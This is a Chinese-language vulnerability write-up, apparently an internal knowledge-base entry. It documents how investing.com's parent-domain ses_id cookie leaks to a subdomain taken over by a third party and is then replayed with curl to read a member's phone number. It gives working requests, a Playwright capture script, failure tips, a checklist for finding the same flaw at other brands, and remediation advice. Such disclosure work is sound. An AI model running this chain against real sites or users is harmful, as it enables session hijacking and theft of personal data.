# 父域作用域 HttpOnly 会话 Cookie 经被顶替子域外泄 → 单 Cookie 读手机号明文

> 目标：investing.com（会员体系 www.investing.com/members-admin/*）
> 泄露端：ai.flagsmith.investing.com（已被与品牌无关的第三方应用 Ajummanager v5.0 顶替）
> 读取端：https://www.investing.com/members-admin/service/getVerifyPhonePopup
> 归类：session-token-leak / pii-disclosure（info-leak）

## 一、原理

链条由两个独立缺陷叠加：

1. **会话 Cookie 挂在父域**：会员登录后服务端下发
   `Set-Cookie: ses_id=<~220 字符>; domain=.investing.com; Path=/; HttpOnly`。
   `HttpOnly` 只禁止 `document.cookie` 读取，**不限制浏览器把该 Cookie 放进发往
   `*.investing.com` 任意子域的请求头**（RFC6265 域匹配）。
2. **同父域子域已被第三方内容顶替**：`ai.flagsmith.investing.com` 解析仍在，但托管的
   SaaS tenant 已不属于品牌方，返回完全无关的第三方应用（title=`Ajummanager (v5.0)`）。
   第三方控制该 origin 的请求日志，因此每个访问者的顶层文档请求都会把 `ses_id` 交过去。

于是「任意已登录会员访问该子域 → 第三方拿到服务端会话凭据」，且该凭据可**离线、脱离浏览器**
使用：不再需要 `accessToken`、`udid`、`cf_clearance`、`__cf_bm`，单独一个 `ses_id` 就能通过
Cloudflare 访问 legacy `/members-admin/*`，读出手机号明文。

**关键认知修正**：不要因为 Cookie 带 `HttpOnly` 就判定「跨子域泄露不成立」。HttpOnly 防的是
JS 读，不是网络层外发；也不要把「非 HttpOnly 的 accessToken」当成唯一可窃凭据。

## 二、前置条件（缺一不成立）

1. 目标会员处于登录态，持有 `ses_id`（任意来源账号，**含未验证邮箱账号**——SignInByEmail 返回
   `Not_Verified_Email` 时 `Set-Cookie` 已下发）。
2. 父域下存在一个**确实被无关第三方顶替**的子域。判定方法见 KB 765 / 769：
   `dig +short CNAME` 核对持有者 + `curl` 得 200 + title/author/CSP 与品牌业务完全无关。
3. 受害者（或复现时自建的登录浏览器 context）在登录态下访问该子域。
4. 复现只用自建账号 + 官方保留虚构号段（如 US `+1 202-555-01xx`），不要写真实用户号码。

## 三、复现步骤（每一步都有硬判据）

> 全程 `curl --noproxy '*'`；本机有 TUN/fake-IP/全局代理时尤其不能省，否则会被按 SNI 打回边缘。

### 0) 信道校准（每批前做，避免把拦截页当结论）

```bash
curl.exe -sk --noproxy '*' -o cal.html -w '%{http_code} %{size_download}\n' \
  "https://www.investing.com/?udid=MARK5199x"
grep -o 'MARK5199x' cal.html | wc -l          # 期望 200，且回显多次

curl.exe -sk --noproxy '*' -o /dev/null -w '%{http_code} %{size_download}\n' \
  "https://www.investing.com/zzq-artx-5199-nosuch"   # 期望 404
```

### 1) 登录取得 ses_id（需真实浏览器过 CF）

```http
POST /members-admin/auth/SignInByEmail HTTP/1.1
Host: www.investing.com
Content-Type: application/x-www-form-urlencoded
X-Requested-With: XMLHttpRequest

email=<self-built account>&password=<pwd>&logintoken=12345&includeTranslations=true&onAuthCompleteAction={"type":"topBar"}
```

实测响应：

```
HTTP 200 / 2739B
{"response":"Not_Verified_Email","is_incomplete_status":true,...}
Set-Cookie: ses_id=<~220 chars>; domain=.investing.com; Path=/; HttpOnly
```

判据：**未验证邮箱也会拿到 ses_id**。用 Playwright `launch(channel="chromium", headless=True)`
直连，先在 `https://www.investing.com/` 与 `/members-admin/login` 过掉 Cloudflare，再发登录。

### 2) 给自建账号造一个可读的手机号（写侧语义见 KB 905）

```http
POST /members-admin/service/getSMSCode HTTP/1.1
Host: www.investing.com
Cookie: ses_id=<ses_id>
X-Requested-With: XMLHttpRequest
Content-Type: application/x-www-form-urlencoded

company_country_ID=5&phone_area=%2B1&phone=2025550149&service=SMS
```

实测响应：`HTTP 200 / 42B {"status":"SUCCESS","msg":"_","delay":"1"}`。
**不要调用 `verifySMSCode`**，此时 `getVerifyPhonePopup` 已经预填该号（实测 200/25081B）。

### 3) 观察第三方 origin 收到父域会话 Cookie

在已登录的 Playwright context 中：

```js
page.on('request', r => { if (r.isNavigationRequest())
  console.log(r.url(), JSON.stringify(r.headers()['cookie'])); });
await page.goto('https://ai.flagsmith.investing.com/');
```

实测：

```
HTTP 200 / 14716B，<title>Ajummanager (v5.0)</title>
顶层文档请求 Cookie 头 1994B
其中 ses_id=<与该会话 context.cookies() 内值逐字节相等>
另含 udid/inudid/smd/cf_clearance/__cf_bm/_hjSession* 等
```

判据：`captured_ses_id === context.cookies().find(c=>c.name==='ses_id').value`
（本次 `cookie_header_equals_final=True`）。注意不止顶层文档，子资源发往同一第三方 origin 的
每个请求都带同一 Cookie 头——第三方日志里是持续性泄露。

### 4) 独立客户端只带 ses_id 离线 replay 读 PII（端到端闭环）

```bash
curl.exe --noproxy '*' -k \
  -H "X-Requested-With: XMLHttpRequest" \
  -H "Cookie: ses_id=<captured>" \
  "https://www.investing.com/members-admin/service/getVerifyPhonePopup"
```

实测：

```
HTTP/1.1 200 OK / Content-Type: text/html / 25086B
<input id="in_member_phone_phone" type="text" maxlength="20" value="2025550149" ...>
<input id="in_member_phone_area" value="+1" ...>
```

注意：**不带** `accessToken`、`udid`、`cf_clearance`、`__cf_bm`；响应会同时下发轮换后的新
`ses_id`（本轮旧值仍被接受，但别长期依赖这一点）。

### 5) 阴性对照（必做，否则 200 可能是兜底页）

```bash
curl.exe --noproxy '*' -k \
  -H "X-Requested-With: XMLHttpRequest" \
  -H "Cookie: ses_id=AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA" \
  "https://www.investing.com/members-admin/service/getVerifyPhonePopup"
```

实测：`HTTP 403 / 5797B`，Cloudflare `<title>Just a moment...</title>` 挑战页。

判据：伪造值 403 + 真值 200 → 200 是有效会话命中的数据页，不是无鉴权兜底。

## 四、常见失败/误判原因

1. **因为 HttpOnly 就放弃**——最典型的误判。HttpOnly 不影响跨子域发送，只影响 JS 读取。
2. 未登录 context 访问子域 → Cookie 头里没有 `ses_id`，`captured=0`。
3. Cookie 是 HostOnly（`domain=www.investing.com`）→ 浏览器不会发给子域，链条不成立。
4. 子域 200 但其实是品牌自有内容（CSP/静态资源都指向品牌域）→ 不是接管，无第三方接收方。
   先 `dig +short CNAME` 核对持有者。
5. replay 时加了 `accessToken`/`udid`/cookie jar，导致无法证明「单个 ses_id 就够」。
6. 忘了 `X-Requested-With: XMLHttpRequest`，走到不同分支或返回整页。
7. 上一次请求轮换了 `ses_id`，用旧值 replay 出现 403/跳登录。
8. 路径大小写触发 Cloudflare 1015 限流（见 KB 771），被当成会话失效。
9. 本机 TUN/全局代理没加 `--noproxy '*'`，响应拿到代理拦截页（大小/标题都对不上）。

## 五、影响与延伸

- 任意已登录会员只要访问一次被顶替的子域，第三方即可离线读取其手机号明文；**无需 XSS、
  无需 udid 桥、无需受害者在线**。
- 第三方 origin 的访问日志天然批量：所有访问者的 `ses_id` 都被记录。
- 叠加 `/members-admin/logout` 不撤销服务端会话（KB 900）→ 受害者登出也无法止血。
- 叠加 `/members-admin/service/sendActivationMail` 无验证改邮箱（KB 896）→ 可向账号接管延伸
  （本任务实测仅到 `{"status":"SUCCESS","msg":"_MAIL_SENT"}`，未宣称接管落地）。
- 与本任务其他条目的分工：KB 769 是「非 HttpOnly accessToken」配置级判定且写明端到端不可独立
  完成；KB 901 是 udid cookie tossing + 模板 XSS 窃 accessToken（落点 users/info email）；
  KB 909 走 udid → AppApi 手机号；KB 905 是号码写入侧。本条是**HttpOnly 会话 Cookie 本身**
  经网络层外发、并单独作为凭据读手机号明文的端到端闭环。

## 六、修复建议

1. `ses_id` 改 **HostOnly**（去掉 `Domain=.investing.com`），或迁到独立认证域；补 `Secure` /
   `SameSite=Lax`。
2. 下线/核查 `ai.flagsmith` 及所有指向已释放 SaaS tenant 的子域，建立 CNAME 巡检。
3. PII 接口（`getVerifyPhonePopup` 等）增加二次校验（`accessToken` / `udid` / 短时 nonce），
   不要只凭会话 Cookie 回显完整号码（可改为掩码 + 重新验证）。
4. `/members-admin/logout` 必须撤销服务端会话。

## 七、同族目标复用判据（四问全 yes 即同构）

1. 会话 Cookie 是否 `Domain=.<brand>.com`（跨子域发送）？
2. 父域下是否有已被无关第三方顶替的子域（200 + 内容/CSP 全指向陌生域）？
3. 该会话 Cookie 能否**单独**（不带其他令牌）通过 CDN/WAF 访问会员接口？
4. 是否存在一个 GET 接口直接回显 PII 预填值（手机号/邮箱/地址）？

## 八、产物与脱敏说明

- 实测账号邮箱、口令、会话值均已脱敏；文中号码 `+1 202-555-0149` 属官方保留虚构号段。
- 原始产物（本任务）：flow.json、captured_subdomain_requests.json、evidence_extract.txt、
  r1_popup_www.hdr/bin、r2_popup_forged.bin（位于任务产物目录，不入库）。